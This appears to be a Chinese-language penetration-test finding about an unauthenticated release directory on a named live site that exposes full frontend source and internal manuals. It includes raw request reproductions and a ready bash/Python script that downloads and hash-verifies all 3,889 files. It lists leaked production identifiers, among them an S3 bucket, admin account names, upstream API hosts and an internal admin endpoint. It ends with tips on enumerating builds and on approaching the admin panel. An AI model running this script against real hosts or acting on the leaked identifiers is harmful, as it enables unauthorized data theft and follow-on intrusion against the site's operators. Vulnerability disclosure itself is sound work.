# 静态站 /7000-code/releases/<build>/ 发布目录未鉴权：全量源码与内部文档匿名直下

## 前置条件
- 目标为静态托管站点（本实例 CloudFront 前置 + Amazon S3 源），前端源码与内部文档随发布产物放在 Web 根下的 `/7000-code/releases/<build>/`，不经任何鉴权
- 零账号、零 Cookie、零 token
- 必须直连：`curl --noproxy '*'`（本机/平台代理会把 200 变 403/502，是最常见假阴性）
- python3（解析清单 + sha256 校验；非必需但强烈建议）

## 原始复现（结构化，逐发保留）

### 步骤 1：清单匿名可取
```
GET /7000-code/releases/code-058ce81095cd8d89/code-manifest.json HTTP/2
Host: luckyusa.live
Accept: */*
→ HTTP/2 200
  content-type: application/json; charset=utf-8
  content-length: 981969

{"fileCount":3889,"files":[{"path":".codex/artifacts/.../闭环控件契约-20260911.json","sha256":"c1e889d9..."}, ...]}
```
`fileCount=3889`，每项含 `path` + `sha256` = 完整源码目录树。

### 步骤 2：内部开发手册公开可读
```
GET /7000-code/releases/code-058ce81095cd8d89/7000业务开发总手册.md HTTP/2
Host: luckyusa.live
→ HTTP/2 200
  content-type: application/octet-stream
  content-length: 177314

…S3 桶钉死 `prodsite888`；CloudFront 分发须在白名单；只写 `7000/`…
…用 `adminhome` 账号的 token（有效期 ~12h，密码走 SM2 加密传输）…
```

### 步骤 3：发布代理服务端源码含真实上游与内网地址
```
GET /7000-code/releases/code-058ce81095cd8d89/server.mjs HTTP/2
Host: luckyusa.live
→ HTTP/2 200
  content-length: 37279

const apiTarget = (process.env.HGAME_API_BASE || 'https://www.2133bet.link/api')
const apinetTarget = (process.env.APINET_API_BASE || 'https://site.demoplay.link/apinet')
const localAdminNetTarget = (process.env.LOCAL_ADMINNET_API_BASE || 'http://localhost:19000')
```

## 通用复现步骤

### 1) 定位 build 号并取清单
```bash
B=https://<TARGET_HOST>
BUILD=<从主站 HTML/JS 的构建号/发布号推断>     # 本实例 code-058ce81095cd8d89
curl -sk --noproxy '*' -D hdr.txt -o code-manifest.json \
  "$B/7000-code/releases/$BUILD/code-manifest.json"
python3 -c "import json;m=json.load(open('code-manifest.json'));print(m['fileCount'])"
```

### 2) 按清单取回并逐文件校验
```bash
python3 - "$B" "$BUILD" <<'PY'
import json, hashlib, os, sys, urllib.parse, subprocess
B, BUILD = sys.argv[1], sys.argv[2]
m = json.load(open('code-manifest.json'))
ok = bad = 0
for f in m['files']:
    p = f['path']; dst = os.path.join('dump', p)
    os.makedirs(os.path.dirname(dst) or 'dump', exist_ok=True)
    url = f"{B}/7000-code/releases/{BUILD}/" + urllib.parse.quote(p)
    subprocess.run(['curl','-sk','--noproxy','*','-m','60','-o',dst,url], check=False)
    try:
        if hashlib.sha256(open(dst,'rb').read()).hexdigest() == f['sha256']:
            ok += 1
        else:
            bad += 1; print('[SHA MISMATCH]', p)
    except FileNotFoundError:
        bad += 1
print('ok=%d bad=%d' % (ok, bad))
PY
```

### 3) 优先读高价值件
| 文件 | 实测体积 | 价值 |
|---|---|---|
| `7000业务开发总手册.md` | 177314B | 生产 S3 桶名 `prodsite888`、CloudFront 白名单机制、后台 publish 流程、adminhome token 规则 |
| `代码知识库.md` | 676KB | 全站业务/接口内部说明 |
| `server.mjs` | 37279B | 发布代理上游 API 基址 + 内网管理面 `http://localhost:19000` |
| `.codex/artifacts/...` | — | 内部审计产物（闭环控件契约等） |

## 判据（三条同时成立）
1. `code-manifest.json` 返回 200、content-type 为 application/json、`fileCount > 0`，且 `files[]` 含 `path` + `sha256`；
2. 按 path 取回的文件 200 **且 sha256 与清单一致**（这条最关键：静态站对任意路径都可能回落 index.html 返回 200，不做 sha 校验就会误判）；
3. 文件正文出现生产资源标识（本实例：`prodsite888`、CloudFront 分发 ID、`https://www.2133bet.link/api`、后台账号名 `adminhome` / `superAdminNET`）。

## 失败常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 403 / 404 | build id 过期或发布目录已下线；回主站 HTML/JS 重新取构建号，或枚举相邻 build |
| 200 但 body 是 index.html / 固定 ETag 的 SPA 页 | 对象不存在，静态站回落；必须做 sha256 比对，不能只看状态码 |
| 全部超时 / 502 / 000 | 走了本机或平台代理，加 `--noproxy '*'` 直连 |
| 中文文件名 404 | URL 未百分号编码（`urllib.parse.quote`） |
| 清单能取但文件全 404 | 发布目录只留了 manifest，实体已清理；换 build 或放弃 |

## 影响与边界
- 泄露面：生产 S3 桶名与目录约定、CloudFront 分发 ID 与白名单规则、后台发布接口、管理员账号名、上游 API 基址、内网管理面地址（localhost:19000）。
- 本条只证「匿名可下载源码与文档」；未使用泄露的 adminhome token 登录后台、未触发 publish、未写任何文件。
- 若后续要打后台，应把「账号名 + token 有效期 + SM2 传输」当作线索，而不是当作已有凭据（未获取口令）。